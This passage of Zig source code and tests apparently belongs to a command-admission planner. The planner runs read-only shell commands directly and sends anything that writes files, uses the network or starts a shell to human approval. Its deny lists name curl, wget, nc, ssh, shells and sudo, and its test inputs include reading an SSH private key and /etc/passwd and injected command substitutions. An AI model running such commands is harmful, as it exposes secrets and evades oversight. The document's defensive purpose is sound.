    argv: *std.ArrayList([]const u8),
) std.mem.Allocator.Error!void {
    try argv.appendSlice(alloc, &.{
        "/usr/bin/git",
        "--no-pager",
        "-c",
        "core.hooksPath=/dev/null",
        "-c",
        "core.fsmonitor=false",
    });
}

fn directGit(argv: []const []const u8) StageAdmission {
    return .{ .direct = .{
        .executable = "/usr/bin/git",
        .argv = argv,
        .environment_profile = .git_read_only,
    } };
}

fn planGitStatus(
    alloc: std.mem.Allocator,
    arguments: []const []const u8,
) std.mem.Allocator.Error!StageAdmission {
    var argv: std.ArrayList([]const u8) = .empty;
    try appendGitPrelude(alloc, &argv);
    try argv.appendSlice(alloc, &.{ "status", "--ignore-submodules=all" });
    for (arguments) |argument| {
        const canonical = if (std.mem.eql(u8, argument, "-s"))
            "--short"
        else if (std.mem.eql(u8, argument, "-b"))
            "--branch"
        else if (std.mem.eql(u8, argument, "--short") or
            std.mem.eql(u8, argument, "--branch") or
            std.mem.eql(u8, argument, "--porcelain") or
            std.mem.eql(u8, argument, "--porcelain=v1") or
            std.mem.eql(u8, argument, "--untracked-files=no") or
            std.mem.eql(u8, argument, "--untracked-files=normal") or
            std.mem.eql(u8, argument, "--untracked-files=all"))
            argument
        else
            return .{ .approval_required = .unsupported_argument };
        try argv.append(alloc, canonical);
    }
    return directGit(try argv.toOwnedSlice(alloc));
}

fn planGitDiff(
    alloc: std.mem.Allocator,
    arguments: []const []const u8,
) std.mem.Allocator.Error!StageAdmission {
    var argv: std.ArrayList([]const u8) = .empty;
    try appendGitPrelude(alloc, &argv);
    try argv.appendSlice(alloc, &.{ "diff", "--no-ext-diff", "--no-textconv", "--color=never" });

    var index: usize = 0;
    while (index < arguments.len and !std.mem.eql(u8, arguments[index], "--")) : (index += 1) {
        const argument = arguments[index];
        if (!(std.mem.eql(u8, argument, "--cached") or
            std.mem.eql(u8, argument, "--staged") or
            std.mem.eql(u8, argument, "--stat") or
            std.mem.eql(u8, argument, "--shortstat") or
            std.mem.eql(u8, argument, "--numstat") or
            std.mem.eql(u8, argument, "--name-only") or
            std.mem.eql(u8, argument, "--name-status") or
            std.mem.eql(u8, argument, "--check") or
            std.mem.eql(u8, argument, "--no-renames")))
        {
            return .{ .approval_required = .unsupported_argument };
        }
        try argv.append(alloc, argument);
    }
    const operands = if (index < arguments.len) arguments[index + 1 ..] else &.{};
    if (operands.len > max_git_pathspecs) {
        return .{ .approval_required = .unsupported_argument };
    }
    try argv.append(alloc, "--");
    try argv.appendSlice(alloc, operands);
    return directGit(try argv.toOwnedSlice(alloc));
}

fn planGitLog(
    alloc: std.mem.Allocator,
    arguments: []const []const u8,
) std.mem.Allocator.Error!StageAdmission {
    var argv: std.ArrayList([]const u8) = .empty;
    try appendGitPrelude(alloc, &argv);
    try argv.appendSlice(alloc, &.{ "log", "--no-ext-diff", "--no-textconv", "--color=never", "--max-count=100" });

    var index: usize = 0;
    while (index < arguments.len and !std.mem.eql(u8, arguments[index], "--")) : (index += 1) {
        const argument = arguments[index];
        if (std.mem.eql(u8, argument, "-n")) {
            if (index + 1 >= arguments.len or !boundedDecimal(arguments[index + 1], max_git_log_count)) {
                return .{ .approval_required = .unsupported_argument };
            }
            try argv.appendSlice(alloc, arguments[index .. index + 2]);
            index += 1;
            continue;
        }
        if (std.mem.startsWith(u8, argument, "--max-count=")) {
            if (!boundedDecimal(argument["--max-count=".len..], max_git_log_count)) {
                return .{ .approval_required = .unsupported_argument };
            }
            try argv.append(alloc, argument);
            continue;
        }
        if (!(std.mem.eql(u8, argument, "--oneline") or
            std.mem.eql(u8, argument, "--stat") or
            std.mem.eql(u8, argument, "--shortstat") or
            std.mem.eql(u8, argument, "--name-only") or
            std.mem.eql(u8, argument, "--name-status") or
            std.mem.eql(u8, argument, "--no-merges") or
            std.mem.eql(u8, argument, "--decorate") or
            std.mem.eql(u8, argument, "--decorate=short") or
            std.mem.eql(u8, argument, "--decorate=no")))
        {
            return .{ .approval_required = .unsupported_argument };
        }
        try argv.append(alloc, argument);
    }
    const operands = if (index < arguments.len) arguments[index + 1 ..] else &.{};
    if (operands.len > max_git_pathspecs) {
        return .{ .approval_required = .unsupported_argument };
    }
    try argv.append(alloc, "--");
    try argv.appendSlice(alloc, operands);
    return directGit(try argv.toOwnedSlice(alloc));
}

fn boundedDecimal(value: []const u8, maximum: usize) bool {
    if (value.len == 0) return false;
    for (value) |byte| if (!std.ascii.isDigit(byte)) return false;
    const parsed = std.fmt.parseUnsigned(usize, value, 10) catch return false;
    return parsed <= maximum;
}

fn isFilesystemMutation(command: []const u8) bool {
    return std.mem.eql(u8, command, "touch") or
        std.mem.eql(u8, command, "rm") or
        std.mem.eql(u8, command, "mkdir") or
        std.mem.eql(u8, command, "rmdir") or
        std.mem.eql(u8, command, "mv") or
        std.mem.eql(u8, command, "cp") or
        std.mem.eql(u8, command, "install") or
        std.mem.eql(u8, command, "chmod") or
        std.mem.eql(u8, command, "chown") or
        std.mem.eql(u8, command, "ln");
}

fn isNetworkCommand(command: []const u8) bool {
    return std.mem.eql(u8, command, "curl") or
        std.mem.eql(u8, command, "wget") or
        std.mem.eql(u8, command, "ssh") or
        std.mem.eql(u8, command, "scp") or
        std.mem.eql(u8, command, "nc");
}

fn isProcessOrSystemCommand(command: []const u8) bool {
    return std.mem.eql(u8, command, "sh") or
        std.mem.eql(u8, command, "bash") or
        std.mem.eql(u8, command, "zsh") or
        std.mem.eql(u8, command, "dash") or
        std.mem.eql(u8, command, "env") or
        std.mem.eql(u8, command, "xargs") or
        std.mem.eql(u8, command, "sudo") or
        std.mem.eql(u8, command, "doas") or
        std.mem.eql(u8, command, "kill") or
        std.mem.eql(u8, command, "pkill") or
        std.mem.eql(u8, command, "nohup");
}

fn ownPlan(
    alloc: std.mem.Allocator,
    command: []const u8,
    resolved_cwd: []const u8,
    temporary: []const TemporaryStage,
) std.mem.Allocator.Error!Admission {
    const owned_command = try mem_utils.dupe(alloc, command);
    errdefer mem_utils.free(alloc, owned_command);
    const cwd = try mem_utils.dupe(alloc, resolved_cwd);
    errdefer mem_utils.free(alloc, cwd);
    const stages = try alloc.alloc(DirectStage, temporary.len);
    var initialized: usize = 0;
    errdefer {
        for (stages[0..initialized]) |stage| {
            for (stage.argv) |arg| mem_utils.free(alloc, arg);
            mem_utils.free(alloc, stage.argv);
        }
        mem_utils.free(alloc, stages);
    }

    for (temporary, 0..) |stage, stage_index| {
        const argv = try alloc.alloc([]const u8, stage.argv.len);
        var argv_initialized: usize = 0;
        errdefer {
            for (argv[0..argv_initialized]) |arg| mem_utils.free(alloc, arg);
            mem_utils.free(alloc, argv);
        }
        for (stage.argv, 0..) |arg, arg_index| {
            argv[arg_index] = try mem_utils.dupe(alloc, arg);
            argv_initialized += 1;
        }
        stages[stage_index] = .{
            .executable = stage.executable,
            .argv = argv,
            .environment_profile = stage.environment_profile,
        };
        initialized += 1;
    }

    return .{ .direct_read_only = .{
        .command = owned_command,
        .cwd = cwd,
        .stages = stages,
    } };
}

fn expectDirect(command: []const u8, target_os: std.Target.Os.Tag) !Admission {
    const admission = try plan(
        std.testing.allocator,
        command,
        "/workspace",
        false,
        target_os,
    );
    if (admission == .approval_required) {
        std.debug.print(
            "expected direct plan for \"{s}\", got {s}\n",
            .{ command, @tagName(admission.approval_required) },
        );
        var unexpected = admission;
        defer unexpected.deinit(std.testing.allocator);
        return error.TestExpectedDirectPlan;
    }
    return admission;
}

fn expectApproval(
    command: []const u8,
    background: bool,
    target_os: std.Target.Os.Tag,
    expected: ApprovalReason,
) !void {
    var admission = try plan(
        std.testing.allocator,
        command,
        "/workspace",
        background,
        target_os,
    );
    defer admission.deinit(std.testing.allocator);

    switch (admission) {
        .direct_read_only => return error.TestExpectedApproval,
        .approval_required => |reason| try std.testing.expectEqual(expected, reason),
    }
}

fn expectArgv(expected: []const []const u8, actual: []const []const u8) !void {
    try std.testing.expectEqual(expected.len, actual.len);
    for (expected, actual) |expected_arg, actual_arg| {
        try std.testing.expectEqualStrings(expected_arg, actual_arg);
    }
}

fn appendShellSingleQuoted(
    list: *std.ArrayList(u8),
    alloc: std.mem.Allocator,
    value: []const u8,
) !void {
    std.debug.assert(std.mem.findScalar(u8, value, '\'') == null);
    try list.append(alloc, '\'');
    try list.appendSlice(alloc, value);
    try list.append(alloc, '\'');
}

fn buildPrintfCommand(
    alloc: std.mem.Allocator,
    format: []const u8,
    data: []const []const u8,
) ![]u8 {
    var command: std.ArrayList(u8) = .empty;
    errdefer command.deinit(alloc);
    try command.appendSlice(alloc, "printf ");
    try appendShellSingleQuoted(&command, alloc, format);
    for (data) |value| {
        try command.append(alloc, ' ');
        try appendShellSingleQuoted(&command, alloc, value);
    }
    return command.toOwnedSlice(alloc);
}

fn expectNativePrintfEquivalent(command: []const u8, target_os: std.Target.Os.Tag) !void {
    var admission = try expectDirect(command, target_os);
    defer admission.deinit(std.testing.allocator);
    const argv = admission.direct_read_only.stages[0].argv;

    const shell_argv = [_][]const u8{ "/bin/sh", "-lc", command };
    const shell_result = try std.process.run(std.testing.allocator, std.testing.io, .{
        .argv = &shell_argv,
    });
    defer std.testing.allocator.free(shell_result.stdout);
    defer std.testing.allocator.free(shell_result.stderr);

    const direct_result = try std.process.run(std.testing.allocator, std.testing.io, .{
        .argv = argv,
    });
    defer std.testing.allocator.free(direct_result.stdout);
    defer std.testing.allocator.free(direct_result.stderr);

    if (!std.meta.eql(shell_result.term, direct_result.term) or
        !std.mem.eql(u8, shell_result.stdout, direct_result.stdout) or
        !std.mem.eql(u8, shell_result.stderr, direct_result.stderr))
    {
        std.debug.print(
            "native printf mismatch target={s} command={s} shell_term={any} direct_term={any} shell_stdout={any} direct_stdout={any} shell_stderr={any} direct_stderr={any}\n",
            .{
                @tagName(target_os),
                command,
                shell_result.term,
                direct_result.term,
                shell_result.stdout,
                direct_result.stdout,
                shell_result.stderr,
                direct_result.stderr,
            },
        );
        return error.TestExpectedEqual;
    }
}

test "planner returns stable reasons for approval-bearing forms" {
    const Case = struct {
        command: []const u8,
        reason: ApprovalReason,
        target_os: std.Target.Os.Tag = .macos,
    };
    const cases = [_]Case{
        .{ .command = "touch created.txt", .reason = .filesystem_write },
        .{ .command = "printf x>created.txt", .reason = .filesystem_write },
        .{ .command = "printf x >> created.txt", .reason = .filesystem_write },
        .{ .command = "printf x 2>errors.txt", .reason = .filesystem_write },
        .{ .command = "cat <> state.txt", .reason = .filesystem_write },
        .{ .command = "rm file", .reason = .filesystem_write },
        .{ .command = "curl https://example.com", .reason = .network_access },
        .{ .command = "printf \"$(touch created.txt)\"", .reason = .dynamic_shell },
        .{ .command = "printf `touch created.txt`", .reason = .dynamic_shell },
        .{ .command = "cat <(touch created.txt)", .reason = .dynamic_shell },
        .{ .command = "git status && touch created.txt", .reason = .unsupported_shell },
        .{ .command = "printf x | tee created.txt", .reason = .unknown_command },
        .{ .command = "printf x | wc -c < input.txt", .reason = .unsupported_input_redirect, .target_os = .linux },
        .{ .command = "sh -c 'printf x'", .reason = .process_or_system },
        .{ .command = "PATH=/tmp ls", .reason = .dynamic_shell },
        .{ .command = "pwd -L", .reason = .unsupported_argument },
        .{ .command = "pwd extra", .reason = .unsupported_argument },
        .{ .command = "ls -R", .reason = .unsupported_argument },
        .{ .command = "ls -L linked-dir", .reason = .unsupported_argument },
        .{ .command = "ls --color=always", .reason = .unsupported_argument },
        .{ .command = "wc -c input.txt", .reason = .unsupported_argument },
        .{ .command = "wc --files0-from=paths", .reason = .unsupported_argument },
        .{ .command = "wc -c '<' /etc/passwd", .reason = .unsupported_argument, .target_os = .linux },
        .{ .command = "git -C other status", .reason = .command_owned_input },
        .{ .command = "git push origin HEAD", .reason = .command_owned_input },
        .{ .command = "git status --ignored", .reason = .unsupported_argument },
        .{ .command = "git status --short -- src", .reason = .unsupported_argument },
        .{ .command = "git diff --ext-diff", .reason = .unsupported_argument },
        .{ .command = "git diff HEAD", .reason = .unsupported_argument },
        .{ .command = "git log -p", .reason = .unsupported_argument },
        .{ .command = "git log -n 1001", .reason = .unsupported_argument },
        .{ .command = "git log --format='%x00'", .reason = .unsupported_argument },
        .{ .command = "cat README.md", .reason = .unsupported_argument },
        .{ .command = "cat /tmp/.ssh/id_ed25519", .reason = .unsupported_argument },
        .{ .command = "head -n -1 README.md", .reason = .unsupported_argument },
        .{ .command = "head -n 10001 README.md", .reason = .unsupported_argument },
        .{ .command = "tail -f app.log", .reason = .unsupported_argument },
        .{ .command = "grep TODO src", .reason = .unsupported_argument },
        .{ .command = "grep -r TODO src", .reason = .unsupported_argument },
        .{ .command = "grep -n", .reason = .unsupported_argument },
        .{ .command = "unknown-reader file", .reason = .unknown_command },
        .{ .command = "wc -c < input.txt", .reason = .unsupported_input_redirect },
        .{ .command = "wc -c < first.txt < second.txt", .reason = .unsupported_input_redirect, .target_os = .linux },
        .{ .command = "printf \"$HOME\"", .reason = .dynamic_shell },
        .{ .command = "printf \"a\\q\"", .reason = .unsupported_shell },
        .{ .command = "printf $'x'", .reason = .dynamic_shell },
        .{ .command = "printf x # comment", .reason = .unsupported_shell },
        .{ .command = "printf x \\\n y", .reason = .unsupported_shell },
        .{ .command = "printf x\r|wc -c", .reason = .unsupported_shell },
        .{ .command = "printf *.txt", .reason = .dynamic_shell },
        .{ .command = "printf ~", .reason = .dynamic_shell },
        .{ .command = "printf 'unterminated", .reason = .unsupported_shell },
        .{ .command = "", .reason = .unknown_command },
    };

    for (cases) |case| {
        try expectApproval(case.command, false, case.target_os, case.reason);
    }
}

test "planner preserves accepted printf argv exactly" {
    const cases = [_]struct {
        command: []const u8,
        expected: []const []const u8,
    }{
        .{ .command = "printf '%s' '<'", .expected = &.{ "/usr/bin/printf", "%s", "<" } },
        .{ .command = "printf '%s' '|'", .expected = &.{ "/usr/bin/printf", "%s", "|" } },
        .{ .command = "printf '%s%s' '-x' 'caf\u{00e9}'", .expected = &.{ "/usr/bin/printf", "%s%s", "-x", "caf\u{00e9}" } },
        .{ .command = "printf '$(touch x)'", .expected = &.{ "/usr/bin/printf", "$(touch x)" } },
    };
    for ([_]std.Target.Os.Tag{ .macos, .linux }) |target_os| {
        for (cases) |case| {
            var admission = try expectDirect(case.command, target_os);
            defer admission.deinit(std.testing.allocator);
            try expectArgv(case.expected, admission.direct_read_only.stages[0].argv);
        }
    }
}

test "planner enforces background and platform boundaries" {
    try expectApproval("pwd", true, .macos, .background_process);
    try expectApproval("pwd", false, .windows, .unsupported_platform);
}

test "planner bounds direct pipelines at eight stages" {
    const accepted = "printf x | wc -c | wc -c | wc -c | wc -c | wc -c | wc -c | wc -c";
    var direct = try expectDirect(accepted, .linux);
    direct.deinit(std.testing.allocator);

    const rejected = accepted ++ " | wc -c";
    try expectApproval(rejected, false, .linux, .process_or_system);
}

test "planner canonicalizes direct stages and per-stage environments" {
    const cases = [_]struct {
        command: []const u8,
        expected: []const []const u8,
        target_os: std.Target.Os.Tag = .macos,
        pipeline: bool = false,
    }{
        .{ .command = "pwd", .expected = &.{ "/bin/pwd", "-P" } },
        .{ .command = "pwd -P", .expected = &.{ "/bin/pwd", "-P" } },
        .{ .command = "ls", .expected = &.{ "/bin/ls", "-q", "--" } },
        .{ .command = "ls src", .expected = &.{ "/bin/ls", "-q", "--", "src" } },
        .{ .command = "ls -la src", .expected = &.{ "/bin/ls", "-q", "-n", "-a", "--", "src" } },
        .{ .command = "ls -- -option-looking-path", .expected = &.{ "/bin/ls", "-q", "--", "-option-looking-path" } },
        .{
            .command = "ls -la src | wc -c",
            .expected = &.{ "/bin/ls", "-q", "-n", "-a", "--", "src" },
            .target_os = .linux,
            .pipeline = true,
        },
        .{ .command = "printf x | wc -c", .expected = &.{ "/usr/bin/printf", "x" }, .pipeline = true },
    };
    for (cases) |case| {
        var admission = try expectDirect(case.command, case.target_os);
        defer admission.deinit(std.testing.allocator);
        const stages = admission.direct_read_only.stages;
        try std.testing.expectEqual(@as(usize, if (case.pipeline) 2 else 1), stages.len);
        try std.testing.expectEqualStrings(case.expected[0], stages[0].executable);
        try expectArgv(case.expected, stages[0].argv);
        try std.testing.expectEqual(EnvironmentProfile.basic_read_only, stages[0].environment_profile);
        if (case.pipeline) {
            try std.testing.expectEqualStrings("/usr/bin/wc", stages[1].executable);
            try expectArgv(&.{ "/usr/bin/wc", "-c" }, stages[1].argv);
            try std.testing.expectEqual(EnvironmentProfile.basic_read_only, stages[1].environment_profile);
        }
    }
}

test "planner pins read-only git inspection to hardened argv and environment" {
    const prelude = [_][]const u8{
        "/usr/bin/git",
        "--no-pager",
        "-c",
        "core.hooksPath=/dev/null",
        "-c",
        "core.fsmonitor=false",
    };
    const cases = [_]struct {
        command: []const u8,
        expected: []const []const u8,
        target_os: std.Target.Os.Tag = .macos,
        pipeline: bool = false,
    }{
        .{ .command = "git status", .expected = &.{ "status", "--ignore-submodules=all" } },
        .{ .command = "git status --short --branch", .expected = &.{ "status", "--ignore-submodules=all", "--short", "--branch" } },
        .{ .command = "git diff --stat", .expected = &.{ "diff", "--no-ext-diff", "--no-textconv", "--color=never", "--stat", "--" } },
        .{ .command = "git diff --name-only -- src", .expected = &.{ "diff", "--no-ext-diff", "--no-textconv", "--color=never", "--name-only", "--", "src" } },
        .{ .command = "git log --oneline -n 5", .expected = &.{ "log", "--no-ext-diff", "--no-textconv", "--color=never", "--max-count=100", "--oneline", "-n", "5", "--" } },
        .{ .command = "git log --max-count=20 -- src", .expected = &.{ "log", "--no-ext-diff", "--no-textconv", "--color=never", "--max-count=100", "--max-count=20", "--", "src" } },
        .{ .command = "git status --short | wc -l", .expected = &.{ "status", "--ignore-submodules=all", "--short" }, .pipeline = true },
    };
    for (cases) |case| {
        var admission = try expectDirect(case.command, case.target_os);
        defer admission.deinit(std.testing.allocator);
        const stages = admission.direct_read_only.stages;
        try std.testing.expectEqual(@as(usize, if (case.pipeline) 2 else 1), stages.len);
        const stage = stages[0];
        try std.testing.expectEqual(EnvironmentProfile.git_read_only, stage.environment_profile);
        try std.testing.expectEqualStrings("/usr/bin/git", stage.executable);
        try std.testing.expectEqual(prelude.len + case.expected.len, stage.argv.len);
        try expectArgv(&prelude, stage.argv[0..prelude.len]);
        try expectArgv(case.expected, stage.argv[prelude.len..]);
        if (case.pipeline) {
            try std.testing.expectEqualStrings("/usr/bin/wc", stages[1].executable);
            try expectArgv(&.{ "/usr/bin/wc", "-l" }, stages[1].argv);
            try std.testing.expectEqual(EnvironmentProfile.basic_read_only, stages[1].environment_profile);
        }
    }
}

test "planner limits bounded readers to pipeline input" {
    const cases = [_]struct {
        command: []const u8,
        expected: []const []const u8,
    }{
        .{ .command = "cat", .expected = &.{"/bin/cat"} },
        .{ .command = "wc", .expected = &.{"/usr/bin/wc"} },
        .{ .command = "wc -Lclmw", .expected = &.{ "/usr/bin/wc", "-L", "-c", "-l", "-m", "-w" } },
        .{ .command = "head", .expected = &.{ "/usr/bin/head", "-n", "10" } },
        .{ .command = "head -n 20", .expected = &.{ "/usr/bin/head", "-n", "20" } },
        .{ .command = "grep -n TODO", .expected = &.{ "/usr/bin/grep", "-n", "--", "TODO" } },
        .{ .command = "grep -Fi -- '-needle'", .expected = &.{ "/usr/bin/grep", "-F", "-i", "--", "-needle" } },
        .{ .command = "tail", .expected = &.{ "/usr/bin/tail", "-n", "10" } },
    };
    for (cases) |case| {
        var admission = try expectDirect(case.command, .macos);
        defer admission.deinit(std.testing.allocator);
        const stage = admission.direct_read_only.stages[0];
        try std.testing.expectEqual(EnvironmentProfile.basic_read_only, stage.environment_profile);
        try expectArgv(case.expected, stage.argv);
    }
}

test "planner implements the total portable printf grammar" {
    const accepted = [_][]const u8{
        "printf x",
        "printf 'hello world'",
        "printf 'hello\\n'",
        "printf '%%'",
        "printf '%s' '--help'",
        "printf '%s' ''",
        "printf '%s' '-leading'",
        "printf '%s' '100%'",
        "printf '%s' '\\x41'",
        "printf '%s' 'caf\u{00e9}'",
        "printf '%s%s' one two",
        "printf 'a\\n%%:%s' value",
        "printf 'a'\"b\"",
    };
    for (accepted) |command| {
        var admission = try expectDirect(command, .macos);
        admission.deinit(std.testing.allocator);
    }

    const rejected = [_][]const u8{
        "printf",
        "printf '' x",
        "printf --help",
        "printf --",
        "printf 'hello\\n' extra",
        "printf ''",
        "printf '-x'",
        "printf '%s'",
        "printf '%s' one two",
        "printf '%s%s' one",
        "printf '%b' x",
        "printf '%d' 1",
        "printf '%.1s' x",
        "printf '%1$s' x",
        "printf '\\t'",
        "printf '\\x41'",
        "printf '%'",
        "printf '\\'",
    };
    for (rejected) |command| {
        try expectApproval(command, false, .macos, .unsupported_argument);
    }
}

test "planner generated native printf matrix matches shell bytes status and stderr" {
    try test_tier.requireSlow();
    const builtin = @import("builtin");
    if (builtin.os.tag != .macos and builtin.os.tag != .linux) {
        return test_tier.skip(.platform_unsupported, "native printf comparison requires macOS or Linux");
    }

    const alloc = std.testing.allocator;
    const data_classes = [_][]const u8{
        "",
        "-leading",
        "100%",
        "\\x41",
        "printable ASCII",
        "caf\u{00e9}",
    };
    for ([_][]const u8{
        "x",
        "hello world",
        "hello\\n",
        "%%",
        "literal\\npercent:%%",
    }) |format| {
        const command = try buildPrintfCommand(alloc, format, &.{});
        defer alloc.free(command);
        try expectNativePrintfEquivalent(command, builtin.os.tag);
    }
    for ([_][]const u8{ "%s", "prefix:%s", "%s:suffix", "a\\n%%:%s" }) |format| {
        for (data_classes) |data| {
            const command = try buildPrintfCommand(alloc, format, &.{data});
            defer alloc.free(command);
            try expectNativePrintfEquivalent(command, builtin.os.tag);
        }
    }
    for (data_classes) |first| {
        for (data_classes) |second| {
            const command = try buildPrintfCommand(alloc, "%s:%s", &.{ first, second });
            defer alloc.free(command);
            try expectNativePrintfEquivalent(command, builtin.os.tag);
        }
    }
}

test "planner native ls policy preserves reviewed target behavior" {
    try test_tier.requireSlow();
    const builtin = @import("builtin");
    if (builtin.os.tag != .macos and builtin.os.tag != .linux) {
        return test_tier.skip(.platform_unsupported, "native ls policy requires macOS or Linux");
    }

    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    var file = try tmp.dir.createFile(std.testing.io, "file", .{ .truncate = true });
    try file.writeStreamingAll(std.testing.io, "file");
    file.close(std.testing.io);
    try tmp.dir.createDir(std.testing.io, "real-dir", .default_dir);
    var inside = try tmp.dir.createFile(std.testing.io, "real-dir/inside", .{ .truncate = true });
    try inside.writeStreamingAll(std.testing.io, "inside");
    inside.close(std.testing.io);
    var option_looking = try tmp.dir.createFile(std.testing.io, "-option-looking", .{ .truncate = true });
    option_looking.close(std.testing.io);
    var hostile = try tmp.dir.createFile(std.testing.io, "\x1bhostile", .{ .truncate = true });
    hostile.close(std.testing.io);
    try tmp.dir.symLink(std.testing.io, "file", "file-link", .{ .is_directory = false });
    try tmp.dir.symLink(std.testing.io, "real-dir", "dir-link", .{ .is_directory = true });

    const cwd = try @import("../shared/io.zig").dirRealpathAlloc(alloc, tmp.dir, ".");
    defer alloc.free(cwd);
    var environment = std.process.Environ.Map.init(alloc);
    defer environment.deinit();
    try environment.put("PATH", "/usr/bin:/bin");
    try environment.put("LC_ALL", "C");
    try environment.put("LANG", "C");

    const Case = struct {
        command: []const u8,
        expected_stdout: ?[]const u8 = null,
        succeeds: bool = true,
    };
    const cases = [_]Case{
        .{ .command = "ls real-dir", .expected_stdout = "inside\n" },
        .{ .command = "ls file-link", .expected_stdout = "file-link\n" },
        .{ .command = "ls dir-link", .expected_stdout = "inside\n" },
        .{ .command = "ls -d dir-link", .expected_stdout = "dir-link\n" },
        .{ .command = "ls -F file-link dir-link", .expected_stdout = "dir-link@\nfile-link@\n" },
        .{ .command = "ls -- -option-looking", .expected_stdout = "-option-looking\n" },
        .{ .command = "ls missing", .succeeds = false },
    };
    for (cases) |case| {
        var admission = try expectDirect(case.command, builtin.os.tag);
        defer admission.deinit(alloc);
        const stage = admission.direct_read_only.stages[0];
        const result = try std.process.run(alloc, std.testing.io, .{
            .argv = stage.argv,
            .cwd = .{ .path = cwd },
            .environ_map = &environment,
        });
        defer alloc.free(result.stdout);
        defer alloc.free(result.stderr);

        const succeeded = switch (result.term) {
            .exited => |code| code == 0,
            else => false,
        };
        try std.testing.expectEqual(case.succeeds, succeeded);
        if (case.expected_stdout) |expected| {
            try std.testing.expectEqualStrings(expected, result.stdout);
            try std.testing.expectEqualStrings("", result.stderr);
        } else {
            try std.testing.expect(result.stderr.len > 0);
        }
    }

    var hostile_failure = try expectDirect("ls '\x1bmissing'", builtin.os.tag);
    defer hostile_failure.deinit(alloc);
    const hostile_failure_result = try std.process.run(alloc, std.testing.io, .{
        .argv = hostile_failure.direct_read_only.stages[0].argv,
        .cwd = .{ .path = cwd },
        .environ_map = &environment,
    });
    defer alloc.free(hostile_failure_result.stdout);
    defer alloc.free(hostile_failure_result.stderr);
    try std.testing.expectEqualStrings("", hostile_failure_result.stdout);
    try std.testing.expect(hostile_failure_result.stderr.len > 0);
    try std.testing.expect(std.mem.findScalar(u8, hostile_failure_result.stderr, 0x1b) == null);

    var bare = try expectDirect("ls", builtin.os.tag);
    defer bare.deinit(alloc);
    const bare_result = try std.process.run(alloc, std.testing.io, .{
        .argv = bare.direct_read_only.stages[0].argv,
        .cwd = .{ .path = cwd },
        .environ_map = &environment,
    });
    defer alloc.free(bare_result.stdout);
    defer alloc.free(bare_result.stderr);
    try std.testing.expectEqualStrings("", bare_result.stderr);
    try std.testing.expect(std.mem.find(u8, bare_result.stdout, "?hostile\n") != null);
    try std.testing.expect(std.mem.findScalar(u8, bare_result.stdout, 0x1b) == null);
    for ([_][]const u8{ "-option-looking\n", "dir-link\n", "file\n", "file-link\n", "real-dir\n" }) |entry| {
        try std.testing.expect(std.mem.find(u8, bare_result.stdout, entry) != null);
    }

    var numeric = try expectDirect("ls -l file", builtin.os.tag);
    defer numeric.deinit(alloc);
    const numeric_stage = numeric.direct_read_only.stages[0];
    const expected_numeric_argv = [_][]const u8{ "/bin/ls", "-q", "-n", "--", "file" };
    try std.testing.expectEqual(expected_numeric_argv.len, numeric_stage.argv.len);
    for (expected_numeric_argv, numeric_stage.argv) |expected, actual| {
        try std.testing.expectEqualStrings(expected, actual);
    }
    const numeric_result = try std.process.run(alloc, std.testing.io, .{
        .argv = numeric_stage.argv,
        .cwd = .{ .path = cwd },
        .environ_map = &environment,
    });
    defer alloc.free(numeric_result.stdout);
    defer alloc.free(numeric_result.stderr);
    try std.testing.expectEqualStrings("", numeric_result.stderr);
    try std.testing.expect(std.mem.endsWith(u8, numeric_result.stdout, " file\n"));
    var fields = std.mem.tokenizeScalar(u8, numeric_result.stdout, ' ');
    _ = fields.next() orelse return error.TestExpectedEqual;
    _ = fields.next() orelse return error.TestExpectedEqual;
    const owner = fields.next() orelse return error.TestExpectedEqual;
    const group = fields.next() orelse return error.TestExpectedEqual;
    _ = try std.fmt.parseInt(u64, owner, 10);
    _ = try std.fmt.parseInt(u64, group, 10);
}

test "planner bounds ls operands at sixty four" {
    var accepted: std.ArrayList(u8) = .empty;
    defer accepted.deinit(std.testing.allocator);
    try accepted.appendSlice(std.testing.allocator, "ls");
    for (0..64) |index| {
        var buffer: [32]u8 = undefined;
        const operand = try std.fmt.bufPrint(&buffer, " path-{d}", .{index});
        try accepted.appendSlice(std.testing.allocator, operand);
    }

    var direct = try expectDirect(accepted.items, .linux);
    direct.deinit(std.testing.allocator);

    try accepted.appendSlice(std.testing.allocator, " overflow");
    try expectApproval(accepted.items, false, .linux, .unsupported_argument);
}
